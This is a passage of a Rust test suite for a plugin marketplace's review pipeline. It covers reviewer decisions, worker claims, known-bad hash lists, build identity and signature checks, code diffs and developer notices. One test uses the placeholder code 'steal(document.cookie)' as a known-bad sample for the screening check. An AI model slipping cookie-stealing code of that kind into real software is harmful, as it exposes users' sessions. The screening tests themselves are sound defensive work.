                ID,
                "1.0.0",
                None,
                &decision(&world, &rex, false, reason).await,
            )
            .await
            .unwrap_err();
        assert!(invalid("reason")(error), "{reason:?}");
    }
    // A note with an approval has the same limit.
    let error = world
        .listings
        .decide(
            &rex,
            ID,
            "1.0.0",
            None,
            &decision(&world, &rex, true, Some(&long)).await,
        )
        .await
        .unwrap_err();
    assert!(invalid("reason")(error));
    let longest = "y".repeat(1000);
    let view = world
        .listings
        .decide(
            &rex,
            ID,
            "1.0.0",
            None,
            &decision(&world, &rex, false, Some(&longest)).await,
        )
        .await
        .unwrap();
    assert_eq!(view.state, State::Rejected);
    let view = mine(&world, &ada, "1.0.0").await;
    assert_eq!(reason(&view), Some(longest));
}

#[tokio::test]
async fn only_what_is_in_review_is_decided() {
    let (world, ada, rex) = listed().await;
    upload(&world, &ada, &signed(ID, "1.0.0", &key(1))).await;
    let yes = decision(&world, &rex, true, None).await;
    let error = world
        .listings
        .decide(&rex, ID, "1.0.0", None, &yes)
        .await
        .unwrap_err();
    assert_eq!(error, Error::NotInReview);
    world.listings.run_checks().await.unwrap();
    approve(&world, &rex, "1.0.0", None).await;
    let error = world
        .listings
        .decide(
            &rex,
            ID,
            "1.0.0",
            None,
            &decision(&world, &rex, false, Some("no")).await,
        )
        .await
        .unwrap_err();
    assert_eq!(error, Error::NotInReview);
}

#[tokio::test]
async fn reviewers_dont_review_their_own_listings() {
    let (world, ada, rex) = listed().await;
    upload(&world, &ada, &signed(ID, "1.0.0", &key(1))).await;
    world.listings.run_checks().await.unwrap();
    let mut own = rex.clone();
    own.account.id.clone_from(&ada.account.id);
    for result in [
        world
            .listings
            .decide(
                &own,
                ID,
                "1.0.0",
                None,
                &decision(&world, &own, true, None).await,
            )
            .await
            .map(|_| ()),
        world.listings.review(&own, ID, "1.0.0").await.map(|_| ()),
    ] {
        assert_eq!(result, Err(Error::Account(accounts::Error::Forbidden)));
    }
}

#[tokio::test]
async fn a_build_is_approved_only_after_its_version() {
    let (world, ada, rex) = listed().await;
    with_build(&world, &ada, &[]).await;
    world.listings.run_checks().await.unwrap();
    let error = world
        .listings
        .decide(
            &rex,
            ID,
            "1.0.0",
            Some("macos"),
            &decision(&world, &rex, true, None).await,
        )
        .await
        .unwrap_err();
    assert_eq!(error, Error::VersionNotApproved);
    approve(&world, &rex, "1.0.0", None).await;
    let view = world
        .listings
        .decide(
            &rex,
            ID,
            "1.0.0",
            Some("macos"),
            &decision(&world, &rex, true, None).await,
        )
        .await
        .unwrap();
    assert_eq!(view.state, State::Approved);
    assert_eq!(build_view(&view).state, State::Approved);
    let log = world.store.log(ID, "1.0.0").await.unwrap();
    assert_eq!(
        (log[3].os.as_deref(), log[3].to),
        (Some("macos"), State::Approved)
    );
    // A build uploaded once its version is published is approved on its own.
    publish(&world, "1.0.0", None).await;
    world
        .listings
        .upload_build(&ada, ID, "1.0.0", "linux", "Focus.dmg", b"image")
        .await
        .unwrap();
    world.listings.run_checks().await.unwrap();
    let view = world
        .listings
        .decide(
            &rex,
            ID,
            "1.0.0",
            Some("linux"),
            &decision(&world, &rex, true, None).await,
        )
        .await
        .unwrap();
    assert_eq!(view.builds[0].os, "linux");
    assert_eq!(view.builds[0].state, State::Approved);
}

#[tokio::test]
async fn a_build_can_be_rejected_before_its_version_is_decided() {
    let (world, ada, rex) = listed().await;
    with_build(&world, &ada, &[]).await;
    world.listings.run_checks().await.unwrap();
    let view = world
        .listings
        .decide(
            &rex,
            ID,
            "1.0.0",
            Some("macos"),
            &decision(&world, &rex, false, Some("Unsigned")).await,
        )
        .await
        .unwrap();
    assert_eq!(view.state, State::InReview);
    let build = build_view(&view);
    assert_eq!(build.state, State::Rejected);
    assert_eq!(
        build.review.as_ref().unwrap().reason.as_deref(),
        Some("Unsigned")
    );
}

#[tokio::test]
async fn deciding_what_isnt_there_is_not_found() {
    let (world, ada, rex) = listed().await;
    with_build(&world, &ada, &[]).await;
    // Another version's Linux build isn't 1.0.0's.
    upload(&world, &ada, &signed(ID, "1.1.0", &key(1))).await;
    world
        .listings
        .upload_build(&ada, ID, "1.1.0", "linux", "Focus.dmg", b"image")
        .await
        .unwrap();
    world.listings.run_checks().await.unwrap();
    let yes = decision(&world, &rex, true, None).await;
    for (id, version, os) in [
        (ID, "1.0.0", Some("linux")),
        (ID, "9.0.0", None),
        ("com.example.none", "1.0.0", None),
    ] {
        let error = world
            .listings
            .decide(&rex, id, version, os, &yes)
            .await
            .unwrap_err();
        assert_eq!(error, Error::Account(accounts::Error::NotFound));
    }
    // Only a reviewer decides.
    assert_eq!(
        world
            .listings
            .decide(&ada, ID, "1.0.0", None, &yes)
            .await
            .unwrap_err(),
        Error::Account(accounts::Error::Forbidden)
    );
}

#[tokio::test]
async fn a_decision_another_reviewer_made_first_is_a_conflict() {
    let store = Arc::new(MemoryStore::default());
    let (world, ada, rex) = listed_in(World::with_store(store.clone())).await;
    upload(&world, &ada, &signed(ID, "1.0.0", &key(1))).await;
    world.listings.run_checks().await.unwrap();
    store.lose_transitions.store(true, Ordering::SeqCst);
    let error = world
        .listings
        .decide(
            &rex,
            ID,
            "1.0.0",
            None,
            &decision(&world, &rex, true, None).await,
        )
        .await
        .unwrap_err();
    assert_eq!(error, Error::Account(accounts::Error::Conflict));
}

// What the developer sees.

#[tokio::test]
async fn developers_see_their_versions_states_and_reasons_newest_first() {
    let (world, ada, rex) = listed().await;
    with_build(&world, &ada, &[]).await;
    upload(&world, &ada, &signed(ID, "1.2.0-beta.1", &key(1))).await;
    upload(&world, &ada, &signed(ID, "1.10.0", &key(1))).await;
    world.listings.run_checks().await.unwrap();
    world
        .listings
        .decide(
            &rex,
            ID,
            "1.10.0",
            None,
            &decision(&world, &rex, false, Some("Crashes")).await,
        )
        .await
        .unwrap();

    let all = world.listings.uploads(&ada, ID).await.unwrap();
    let states: Vec<(&str, State, Option<String>)> = all
        .iter()
        .map(|v| (v.version.as_str(), v.state, reason(v)))
        .collect();
    assert_eq!(
        states,
        [
            ("1.10.0", State::Rejected, Some("Crashes".to_owned())),
            ("1.2.0-beta.1", State::InReview, None),
            ("1.0.0", State::InReview, None),
        ]
    );
    assert_eq!(all[2].builds.len(), 1);
    assert!(all[2].builds[0].review.is_some());
    assert!(all[0].builds.is_empty());

    // Only the listing's owner.
    let bob = world.publisher("bob@example.com", &key(2)).await;
    assert_eq!(
        world.listings.uploads(&bob, ID).await.unwrap_err(),
        Error::Account(accounts::Error::Forbidden)
    );
    assert_eq!(
        world
            .listings
            .uploads(&ada, "com.example.none")
            .await
            .unwrap_err(),
        Error::Account(accounts::Error::NotFound)
    );
}

#[tokio::test]
async fn a_developers_session_lists_their_listings_with_every_version() {
    let (world, ada, rex) = listed().await;
    let mut draft = input();
    draft.name = "Alarm".to_owned();
    world
        .listings
        .put_listing(&ada, "com.example.alarm", &draft)
        .await
        .unwrap();
    upload(&world, &ada, &signed(ID, "1.0.0", &key(1))).await;
    world.listings.run_checks().await.unwrap();
    world
        .listings
        .decide(
            &rex,
            ID,
            "1.0.0",
            None,
            &decision(&world, &rex, false, Some("Crashes")).await,
        )
        .await
        .unwrap();

    let session = world.session("ada@example.com").await;
    let own = world
        .listings
        .mine(&world.principal(&session).await)
        .await
        .unwrap();
    let names: Vec<(&str, &str, Kind)> = own
        .iter()
        .map(|l| (l.id.as_str(), l.name.as_str(), l.kind))
        .collect();
    assert_eq!(
        names,
        [
            ("com.example.alarm", "Alarm", Kind::Both),
            (ID, "Focus", Kind::Both)
        ]
    );
    assert!(own[0].versions.is_empty());
    assert_eq!(own[1].versions.len(), 1);
    assert_eq!(reason(&own[1].versions[0]), Some("Crashes".to_owned()));

    // Only a session: an API token manages no account.
    assert_eq!(
        world.listings.mine(&ada).await.unwrap_err(),
        Error::Account(accounts::Error::Forbidden)
    );
    // Someone without listings has none.
    let bob = world.session("bob@example.com").await;
    let none = world.listings.mine(&world.principal(&bob).await).await;
    assert_eq!(none.unwrap(), []);
}

#[tokio::test]
async fn listing_a_developers_listings_fails_with_the_store() {
    let world = World::with_store(Arc::new(BrokenStore));
    let principal = Principal {
        account: notcho_marketplace::store::Account::default(),
        token: notcho_marketplace::store::Token {
            id: "t".to_owned(),
            account_id: String::new(),
            hash: String::new(),
            scopes: vec!["session".to_owned()],
            label: "session".to_owned(),
            created_at: 0,
            expires_at: None,
        },
    };
    assert!(matches!(
        world.listings.mine(&principal).await.unwrap_err(),
        Error::Account(accounts::Error::Internal(_))
    ));
}

// One worker at a time (NOT-532).

#[tokio::test]
async fn a_file_another_instance_claimed_is_left_to_it_until_its_claim_ends() {
    let (world, ada, _) = listed().await;
    upload(&world, &ada, &signed(ID, "1.0.0", &key(1))).await;
    let now = world.clock.now();
    // Another instance claimed it a moment ago.
    assert!(
        world
            .store
            .claim_check(ID, "1.0.0", None, now, now + CLAIM_SECONDS)
            .await
            .unwrap()
    );
    assert_eq!(world.listings.run_checks().await.unwrap(), 0);
    assert_eq!(world.scanner.scans.load(Ordering::SeqCst), 0);
    assert_eq!(mine(&world, &ada, "1.0.0").await.state, State::Pending);
    // Its claim ends after 15 minutes, as if it stopped: then this one checks it.
    world.clock.advance(CLAIM_SECONDS - 1);
    assert_eq!(world.listings.run_checks().await.unwrap(), 0);
    world.clock.advance(1);
    assert_eq!(world.listings.run_checks().await.unwrap(), 1);
    assert_eq!(world.scanner.scans.load(Ordering::SeqCst), 1);
}

#[tokio::test]
async fn a_build_another_instance_claimed_is_left_to_it() {
    let (world, ada, _) = listed().await;
    with_build(&world, &ada, &[]).await;
    let now = world.clock.now();
    assert!(
        world
            .store
            .claim_check(ID, "1.0.0", Some("macos"), now, now + CLAIM_SECONDS)
            .await
            .unwrap()
    );
    // Only the version is checked here.
    assert_eq!(world.listings.run_checks().await.unwrap(), 1);
    let view = mine(&world, &ada, "1.0.0").await;
    assert_eq!(build_view(&view).state, State::Pending);
}

#[tokio::test]
async fn an_instance_holds_its_claim_for_15_minutes_and_a_lost_rejection_mails_nothing() {
    let store = Arc::new(MemoryStore::default());
    let (world, ada, _) = listed_in(World::with_store(store.clone())).await;
    let bytes = signed(ID, "1.0.0", &key(1));
    world.scanner.infected.lock().unwrap().push(hash(&bytes));
    upload(&world, &ada, &bytes).await;
    // Another worker moves it first: this run's claim stays, and it mails nothing.
    store.lose_races.store(true, Ordering::SeqCst);
    assert_eq!(world.listings.run_checks().await.unwrap(), 0);
    assert!(world.mailer.notices.lock().unwrap().is_empty());
    let claim = |now: i64| world.store.claim_check(ID, "1.0.0", None, now, now + 1);
    world.clock.advance(CLAIM_SECONDS - 1);
    assert!(!claim(world.clock.now()).await.unwrap());
    world.clock.advance(1);
    assert!(claim(world.clock.now()).await.unwrap());
}

#[tokio::test]
async fn two_instances_running_the_checks_at_once_scan_each_file_once() {
    let (world, ada, _) = listed().await;
    with_build(&world, &ada, &[]).await;
    let (first, second) = tokio::join!(world.listings.run_checks(), world.listings.run_checks());
    assert_eq!(first.unwrap() + second.unwrap(), 2);
    assert_eq!(world.scanner.scans.load(Ordering::SeqCst), 2);
}

// Known-bad files (NOT-532).

#[test]
fn the_known_bad_list_is_one_sha256_a_line() {
    let a = "a".repeat(64);
    let text = format!(
        "# withdrawn payloads\n\n{a}\n  sha256:{} the 2026 skimmer  \n",
        "B".repeat(64)
    );
    assert_eq!(
        known_bad(&text),
        Ok(vec![
            format!("sha256:{a}"),
            format!("sha256:{}", "b".repeat(64))
        ])
    );
    assert_eq!(known_bad(""), Ok(vec![]));
    for (bad, line) in [
        ("abc", 1),
        (&format!("{a}\n{}", "g".repeat(64)), 2),
        (&format!("sha1:{a}"), 1),
        (&"a".repeat(63), 1),
    ] {
        assert_eq!(
            known_bad(bad),
            Err(format!(
                "MARKET_KNOWN_BAD line {line}: not a SHA-256 in hex"
            ))
        );
    }
}

#[tokio::test]
async fn a_package_or_its_code_on_the_known_bad_list_is_rejected() {
    let code = "steal(document.cookie)";
    let bad_package = signed(ID, "1.0.0", &key(1));
    let world = World::with_known_bad(vec![hash(&bad_package), hash(code.as_bytes())]);
    let (world, ada, _) = listed_in(world).await;
    upload(&world, &ada, &bad_package).await;
    let carrier = signed_code(&manifest(ID, "1.1.0"), code, &key(1), vec![]);
    upload(&world, &ada, &carrier).await;
    upload(&world, &ada, &signed(ID, "1.2.0", &key(1))).await;
    world.listings.run_checks().await.unwrap();

    let whole = mine(&world, &ada, "1.0.0").await;
    assert_eq!(whole.state, State::Rejected);
    let why = format!(
        "automated checks failed: known-bad: the file is on the known-bad list ({})",
        hash(&bad_package)
    );
    assert_eq!(reason(&whole), Some(why));
    let inner = mine(&world, &ada, "1.1.0").await;
    assert_eq!(inner.state, State::Rejected);
    assert_eq!(
        detail(&report_of(&inner), "known-bad"),
        format!(
            "index.js is on the known-bad list ({})",
            hash(code.as_bytes())
        )
    );
    let clean = mine(&world, &ada, "1.2.0").await;
    assert_eq!(clean.state, State::InReview);
    assert_eq!(
        detail(&report_of(&clean), "known-bad"),
        "not on the known-bad list"
    );
}

#[tokio::test]
async fn a_build_on_the_known_bad_list_is_rejected() {
    let package = signed(ID, "1.0.0", &key(1));
    let build = zip_bytes(&[("Plugins/com.example.focus-1.0.0.notchoplugin", &package)]);
    let world = World::with_known_bad(vec![hash(&build)]);
    let (world, ada, _) = listed_in(world).await;
    upload(&world, &ada, &package).await;
    world
        .listings
        .upload_build(&ada, ID, "1.0.0", "linux", "Focus.zip", &build)
        .await
        .unwrap();
    world.listings.run_checks().await.unwrap();
    let view = mine(&world, &ada, "1.0.0").await;
    assert_eq!(build_view(&view).state, State::Rejected);
    assert_eq!(
        detail(&build_report(&view), "known-bad"),
        format!("the file is on the known-bad list ({})", hash(&build))
    );
}

// App builds: bundle id, version and signature (NOT-532).

/// The macOS build of `ID` 1.0.0 with this config and Info.plist (none when `None`), checked;
/// the `app` check's outcome and detail.
async fn app_check(config: Option<&str>, plist: Option<&[u8]>) -> (String, String) {
    let (world, ada, _) = listed().await;
    let package = signed(ID, "1.0.0", &key(1));
    let mut files: Vec<(&str, &[u8])> = vec![(
        "Focus.app/Contents/Resources/Plugins/com.example.focus-1.0.0.notchoplugin",
        &package,
    )];
    if let Some(config) = config {
        files.push((
            "Focus.app/Contents/Resources/notcho-app.json",
            config.as_bytes(),
        ));
    }
    if let Some(plist) = plist {
        files.push(("Focus.app/Contents/Info.plist", plist));
    }
    with_build(&world, &ada, &files).await;
    world.listings.run_checks().await.unwrap();
    let report = build_report(&mine(&world, &ada, "1.0.0").await);
    let outcome = outcomes(&report)
        .into_iter()
        .find(|(name, _)| name == "app")
        .unwrap()
        .1;
    (outcome, detail(&report, "app"))
}

fn fail(detail: &str) -> (String, String) {
    ("fail".to_owned(), detail.to_owned())
}

#[tokio::test]
async fn a_builds_bundle_id_and_version_must_be_its_manifests() {
    let plist = info_plist(ID, "1.0.0");
    let good = app_config(ID, "1.0.0");
    assert_eq!(
        app_check(Some(&good), Some(plist.as_bytes())).await,
        (
            "pass".to_owned(),
            "bundle id com.example.focus, version 1.0.0".to_owned()
        )
    );
    // The config names another bundle id, version or package.
    assert_eq!(
        app_check(
            Some(&app_config("com.example.other", "1.0.1")),
            Some(plist.as_bytes())
        )
        .await,
        fail(
            "notcho-app.json's bundle id is com.example.other, not com.example.focus; \
             notcho-app.json's version is 1.0.1, not 1.0.0"
        )
    );
    let mut other = serde_json::from_str::<Value>(&good).unwrap();
    other["plugin"] = json!("Plugins/other.notchoplugin");
    assert_eq!(
        app_check(Some(&other.to_string()), Some(plist.as_bytes())).await,
        fail(
            "notcho-app.json's plugin is Plugins/other.notchoplugin, not \
             Plugins/com.example.focus-1.0.0.notchoplugin"
        )
    );
    // So does the Info.plist.
    assert_eq!(
        app_check(
            Some(&good),
            Some(info_plist("com.example.other", "2.0.0").as_bytes())
        )
        .await,
        fail(
            "Info.plist's CFBundleIdentifier is com.example.other, not com.example.focus; \
             Info.plist's CFBundleShortVersionString is 2.0.0, not 1.0.0"
        )
    );
    // A key the Info.plist lacks, or whose value isn't a string, is none.
    assert_eq!(
        app_check(
            Some(&good),
            Some(b"<plist><dict><key>CFBundleIdentifier</key><true/></dict></plist>")
        )
        .await,
        fail(
            "Info.plist's CFBundleIdentifier is none, not com.example.focus; \
             Info.plist's CFBundleShortVersionString is none, not 1.0.0"
        )
    );
}

#[tokio::test]
async fn a_build_without_its_config_or_info_plist_is_rejected() {
    let plist = info_plist(ID, "1.0.0");
    assert_eq!(
        app_check(None, Some(plist.as_bytes())).await,
        fail("has no notcho-app.json")
    );
    assert_eq!(
        app_check(Some("not json"), Some(plist.as_bytes())).await,
        fail("notcho-app.json doesn't read")
    );
    assert_eq!(
        app_check(Some(&app_config(ID, "1.0.0")), None).await,
        fail("has no Focus.app/Contents/Info.plist")
    );
}

#[tokio::test]
async fn a_binary_info_plist_is_left_to_the_reviewer() {
    assert_eq!(
        app_check(Some(&app_config(ID, "1.0.0")), Some(b"bplist00\x01\x02")).await,
        (
            "warn".to_owned(),
            "Info.plist is binary: check its bundle id and version by hand".to_owned()
        )
    );
}

#[tokio::test]
async fn a_windows_or_linux_build_has_its_config_and_no_info_plist() {
    let (world, ada, _) = listed().await;
    let package = signed(ID, "1.0.0", &key(1));
    upload(&world, &ada, &package).await;
    let config = app_config(ID, "1.0.0");
    let build = zip_bytes(&[
        (
            "Focus/Plugins/com.example.focus-1.0.0.notchoplugin",
            &package,
        ),
        ("Focus/notcho-app.json", config.as_bytes()),
        ("Focus/focus", b"elf"),
    ]);
    world
        .listings
        .upload_build(&ada, ID, "1.0.0", "linux", "Focus.zip", &build)
        .await
        .unwrap();
    world.listings.run_checks().await.unwrap();
    let report = build_report(&mine(&world, &ada, "1.0.0").await);
    assert_eq!(
        detail(&report, "app"),
        "bundle id com.example.focus, version 1.0.0"
    );
    // A config at the top of the zip is beside its `Plugins/` too; a file whose name only ends
    // like it isn't one.
    let build = zip_bytes(&[
        ("Plugins/com.example.focus-1.0.0.notchoplugin", &package),
        ("Focus/my-notcho-app.json", b"{}"),
        ("notcho-app.json", config.as_bytes()),
    ]);
    world
        .listings
        .upload_build(&ada, ID, "1.0.0", "windows", "Focus.zip", &build)
        .await
        .unwrap();
    world.listings.run_checks().await.unwrap();
    let view = mine(&world, &ada, "1.0.0").await;
    let windows = view.builds.iter().find(|b| b.os == "windows").unwrap();
    let windows = windows.review.as_ref().unwrap().report.clone().unwrap();
    assert_eq!(
        detail(&windows, "app"),
        "bundle id com.example.focus, version 1.0.0"
    );
    // Linux has no code signature to look at.
    assert_eq!(
        detail(&report, "signature"),
        "Linux apps carry no code signature"
    );
    // Only the Windows build's signature went through the port.
    assert_eq!(world.signing.calls.load(Ordering::SeqCst), 1);
}

#[tokio::test]
async fn a_build_that_isnt_a_zip_or_whose_manifest_doesnt_read_leaves_its_identity_to_the_reviewer()
{
    let (world, ada, _) = listed().await;
    upload(&world, &ada, &signed(ID, "1.0.0", &key(1))).await;
    world
        .listings
        .upload_build(&ada, ID, "1.0.0", "macos", "Focus.dmg", b"a disk image")
        .await
        .unwrap();
    world.listings.run_checks().await.unwrap();
    let report = build_report(&mine(&world, &ada, "1.0.0").await);
    assert_eq!(
        detail(&report, "app"),
        "not a zip: check by hand that it is com.example.focus 1.0.0"
    );
    // A version recorded with a manifest that doesn't read (only by hand).
    let mut row = record(ID, "2.0.0", State::Approved, 0);
    row.manifest = "{}".to_owned();
    world.store.insert_version(&row).await.unwrap();
    world
        .listings
        .upload_build(&ada, ID, "2.0.0", "macos", "Focus.zip", &zip(&[("a", "b")]))
        .await
        .unwrap();
    world.listings.run_checks().await.unwrap();
    let all = world.listings.uploads(&ada, ID).await.unwrap();
    let two = all.iter().find(|v| v.version == "2.0.0").unwrap();
    assert_eq!(
        detail(&build_report(two), "app"),
        "the version's manifest doesn't read: check its bundle id and version by hand"
    );
}

#[tokio::test]
async fn a_builds_signature_is_checked_through_the_port() {
    let (world, ada, _) = listed().await;
    world
        .signing
        .answer(Ok(Signing::Unverified("no code signature".to_owned())));
    with_build(&world, &ada, &[]).await;
    world.listings.run_checks().await.unwrap();
    let view = mine(&world, &ada, "1.0.0").await;
    // Unsigned warns: the reviewer decides.
    assert_eq!(build_view(&view).state, State::InReview);
    let report = build_report(&view);
    assert_eq!(outcomes(&report)[4], pairs(&[("signature", "warn")])[0]);
    assert_eq!(detail(&report, "signature"), "no code signature");
    assert_eq!(world.signing.calls.load(Ordering::SeqCst), 1);
}

#[tokio::test]
async fn a_signature_check_that_fails_leaves_it_to_the_reviewer() {
    let (world, ada, _) = listed().await;
    world
        .signing
        .answer(Err(PortError("verifier down".to_owned())));
    with_build(&world, &ada, &[]).await;
    world.listings.run_checks().await.unwrap();
    let report = build_report(&mine(&world, &ada, "1.0.0").await);
    assert_eq!(outcomes(&report)[4], pairs(&[("signature", "warn")])[0]);
    assert_eq!(
        detail(&report, "signature"),
        "the signature check didn't run (verifier down): check it by hand"
    );
}

// The code diff (NOT-532).

#[test]
fn code_is_pretty_printed_a_statement_a_line() {
    assert_eq!(
        pretty_code("function a(){return 1;}var b=2;"),
        "function a(){\n  return 1;\n}\nvar b=2;"
    );
    // A for loop's semicolons stay on its line; a closing brace before `)` or `,` keeps it.
    assert_eq!(
        pretty_code("for(i=0;i<3;i++){f(function(){x()},1)}"),
        "for(i=0;i<3;i++){\n  f(function(){\n    x()\n  },1)\n}"
    );
    // A callback's statements break inside a call's parentheses.
    assert_eq!(
        pretty_code("f(function(){a();b()});"),
        "f(function(){\n  a();\n  b()\n});"
    );
    // A stray closing brace doesn't indent below nothing.
    assert_eq!(pretty_code("}a;"), "}\na;");
    // Strings, escapes and comments are left as they are.
    assert_eq!(
        pretty_code(r#"a='{;}';b="it\";s";c=`${d}`;"#),
        "a='{;}';\nb=\"it\\\";s\";\nc=`${d}`;"
    );
    assert_eq!(
        pretty_code("// a;{\nb;/* ;{} */c"),
        "// a;{\nb;\n/* ;{} */c"
    );
    assert_eq!(pretty_code("/*/;*/a;/**/b;"), "/*/;*/a;\n/**/b;");
    // A comment that starts mid-line ends at its own `*/`.
    assert_eq!(pretty_code("a/**/b;c;"), "a/**/b;\nc;");
    // The code's line breaks end a line where the comment's don't; only a line's first row is
    // indented.
    assert_eq!(pretty_code("{a\nb/* c\nd */}"), "{\n  a\n  b/* c\nd */\n}");
    // Line breaks inside a comment or a template string are theirs; a lone slash divides.
    assert_eq!(
        pretty_code("/* a;\nb */c;`d\ne`;f=g/h;"),
        "/* a;\nb */c;\n`d\ne`;\nf=g/h;"
    );
    // The code's own line breaks and indentation give way to the printer's.
    assert_eq!(pretty_code("  a;\n\n    b\r\n}"), "a;\nb\n}");
}

#[test]
fn a_code_diff_shows_the_changed_lines_with_three_of_context() {
    let lines = |range: std::ops::Range<u32>| range.map(|n| format!("s{n};")).collect::<String>();
    // Nothing before: every line is new.
    assert_eq!(code_diff("", "a;b;"), "+ a;\n+ b;");
    assert_eq!(code_diff("a;", "a;"), "  a;");
    assert_eq!(code_diff("", ""), "");
    let old = lines(0..20);
    let new = old.replace("s10;", "t10;");
    assert_eq!(
        code_diff(&old, &new),
        "… 7 unchanged lines\n  s7;\n  s8;\n  s9;\n- s10;\n+ t10;\n  s11;\n  s12;\n  s13;\n\
         … 6 unchanged lines"
    );
    // Lines that moved: the longest common run stays, the rest is removed and added.
    assert_eq!(code_diff("a;b;c;", "b;c;a;"), "- a;\n  b;\n  c;\n+ a;");
    assert_eq!(code_diff("a;b;c;", "b;"), "- a;\n  b;\n- c;");
    // Two changes three lines apart share their context.
    let new = old.replace("s5;", "t5;").replace("s9;", "t9;");
    assert!(code_diff(&old, &new).contains("- s5;\n+ t5;\n  s6;\n  s7;\n  s8;\n- s9;"));
    // Seven unchanged lines between changes are all shown; eight keep three on each side.
    let new = old.replace("s2;", "t2;").replace("s10;", "t10;");
    assert!(code_diff(&old, &new).contains("- s2;\n+ t2;\n  s3;\n  s4;\n  s5;\n  s6;\n  s7;"));
    let new = old.replace("s2;", "t2;").replace("s11;", "t11;");
    assert!(code_diff(&old, &new).contains("  s5;\n… 2 unchanged lines\n  s8;"));
}

#[test]
fn a_huge_code_diff_is_cut() {
    let old: String = (0..40_000).map(|n| format!("a{n};")).collect();
    let new: String = (0..40_000).map(|n| format!("b{n};")).collect();
    let diff = code_diff(&old, &new);
    assert!(diff.len() <= 256 * 1024 + 40, "{}", diff.len());
    assert!(
        diff.ends_with("\n… cut at 262144 bytes"),
        "{}",
        &diff[diff.len() - 40..]
    );
    assert!(diff.starts_with("- a0;\n- a1;"));
    // A diff of exactly 256 KiB isn't cut.
    assert_eq!(code_diff("", &"a".repeat(262_142)).len(), 262_144);
    // The cut never splits a character: here it falls inside an `é`.
    let wide = vec!["é".repeat(100); 2000].join("\n");
    let diff = code_diff("", &wide);
    assert!(diff.ends_with("\n… cut at 262144 bytes"));
    assert_eq!(diff.len(), 262_143 + "\n… cut at 262144 bytes".len());
}

#[test]
fn a_code_diff_keeps_the_longest_common_run_of_lines() {
    // Against a plain longest-common-subsequence count, on many small pseudo-random pairs.
    fn longest(a: &[char], b: &[char]) -> usize {
        let mut table = vec![vec![0; b.len() + 1]; a.len() + 1];
        for i in (0..a.len()).rev() {
            for j in (0..b.len()).rev() {
                table[i][j] = if a[i] == b[j] {
                    table[i + 1][j + 1] + 1
                } else {
                    table[i + 1][j].max(table[i][j + 1])
                };
            }
        }
        table[0][0]
    }
    let mut seed = 7_u32;
    let mut next = |n: u32| {
        seed = seed.wrapping_mul(1_103_515_245).wrapping_add(12_345);
        (seed >> 16) % n
    };
    for _ in 0..300 {
        let mut make = || -> Vec<char> {
            let len = next(9);
            (0..len)
                .map(|_| char::from(b'a' + u8::try_from(next(4)).unwrap()))
                .collect()
        };
        let (a, b) = (make(), make());
        let code = |lines: &[char]| lines.iter().map(|c| format!("{c};")).collect::<String>();
        let diff = code_diff(&code(&a), &code(&b));
        let mut kept = 0;
        for line in diff.lines() {
            if let Some(folded) = line.strip_prefix("… ") {
                kept += folded.split(' ').next().unwrap().parse::<usize>().unwrap();
            } else if line.starts_with("  ") {
                kept += 1;
            }
        }
        let common = longest(&a, &b);
        assert_eq!(kept, common, "{a:?} {b:?}\n{diff}");
        assert_eq!(diff.matches("- ").count(), a.len() - common, "{diff}");
        assert_eq!(diff.matches("+ ").count(), b.len() - common, "{diff}");
    }
    // At exactly the table's limit, 2000 lines by 2000, the diff is still the longest one.
    let side = |prefix: &str| {
        (0..2000)
            .map(|n| {
                if n == 1000 {
                    "common;".to_owned()
                } else {
                    format!("{prefix}{n};")
                }
            })
            .collect::<String>()
    };
    assert!(code_diff(&side("o"), &side("n")).contains("\n  common;\n"));
}

#[tokio::test]
async fn the_report_shows_the_code_diff_against_the_last_approved_version() {
    let (world, ada, rex) = listed().await;
    let first = signed_code(&manifest(ID, "1.0.0"), "a();b();", &key(1), vec![]);
    upload(&world, &ada, &first).await;
    world.listings.run_checks().await.unwrap();
    // The first version's diff is all its code.
    let report = report_of(&mine(&world, &ada, "1.0.0").await);
    assert_eq!(report["code_diff"], "+ a();\n+ b();");
    approve(&world, &rex, "1.0.0", None).await;
    let second = signed_code(&manifest(ID, "1.1.0"), "a();c();", &key(1), vec![]);
    upload(&world, &ada, &second).await;
    world.listings.run_checks().await.unwrap();
    let report = report_of(&mine(&world, &ada, "1.1.0").await);
    assert_eq!(report["code_diff"], "  a();\n- b();\n+ c();");
    assert_eq!(report["diff"]["previous"], "1.0.0");
}

// Notices to the developer (NOT-532).

#[tokio::test]
async fn the_developer_is_mailed_each_decision() {
    let (world, ada, rex) = listed().await;
    with_build(&world, &ada, &[]).await;
    world.listings.run_checks().await.unwrap();
    // Going to review isn't a decision.
    assert!(world.mailer.notices.lock().unwrap().is_empty());
    world
        .listings
        .decide(
            &rex,
            ID,
            "1.0.0",
            None,
            &decision(&world, &rex, true, Some("Nice")).await,
        )
        .await
        .unwrap();
    world
        .listings
        .decide(
            &rex,
            ID,
            "1.0.0",
            Some("macos"),
            &decision(&world, &rex, false, Some("Unsigned")).await,
        )
        .await
        .unwrap();
    let notices = world.mailer.notices.lock().unwrap().clone();
    let to = ada.account.email.clone().unwrap();
    assert_eq!(
        notices,
        [
            (
                to.clone(),
                "com.example.focus 1.0.0 was approved".to_owned(),
                "A reviewer approved com.example.focus 1.0.0 on the notcho marketplace; it \
                 will be published shortly.\n\nTheir note: Nice"
                    .to_owned()
            ),
            (
                to,
                "the macos build of com.example.focus 1.0.0 was rejected".to_owned(),
                "A reviewer rejected the macos build of com.example.focus 1.0.0 on the notcho \
                 marketplace.\n\nWhy: Unsigned"
                    .to_owned()
            ),
        ]
    );
}

#[tokio::test]
async fn the_developer_is_mailed_when_the_checks_reject_an_upload() {
    let (world, ada, _) = listed().await;
    let bytes = signed(ID, "1.0.0", &key(1));
    world.scanner.infected.lock().unwrap().push(hash(&bytes));
    upload(&world, &ada, &bytes).await;
    world.listings.run_checks().await.unwrap();
    let notices = world.mailer.notices.lock().unwrap().clone();
    assert_eq!(notices.len(), 1);
    assert_eq!(notices[0].0, "ada@example.com");
    assert_eq!(notices[0].1, "com.example.focus 1.0.0 was rejected");
    assert_eq!(
        notices[0].2,
        "The automated checks rejected com.example.focus 1.0.0 on the notcho marketplace.\n\n\
         Why: automated checks failed: malware: found Eicar-Test-Signature"
    );
}

#[tokio::test]
async fn a_decision_holds_when_its_notice_cant_be_mailed() {
    let (world, ada, rex) = listed().await;
    upload(&world, &ada, &signed(ID, "1.0.0", &key(1))).await;
    world.listings.run_checks().await.unwrap();
    world.mailer.down.store(true, Ordering::SeqCst);
    let view = world
        .listings
        .decide(
            &rex,
            ID,
            "1.0.0",
            None,
            &decision(&world, &rex, true, None).await,
        )
        .await
        .unwrap();
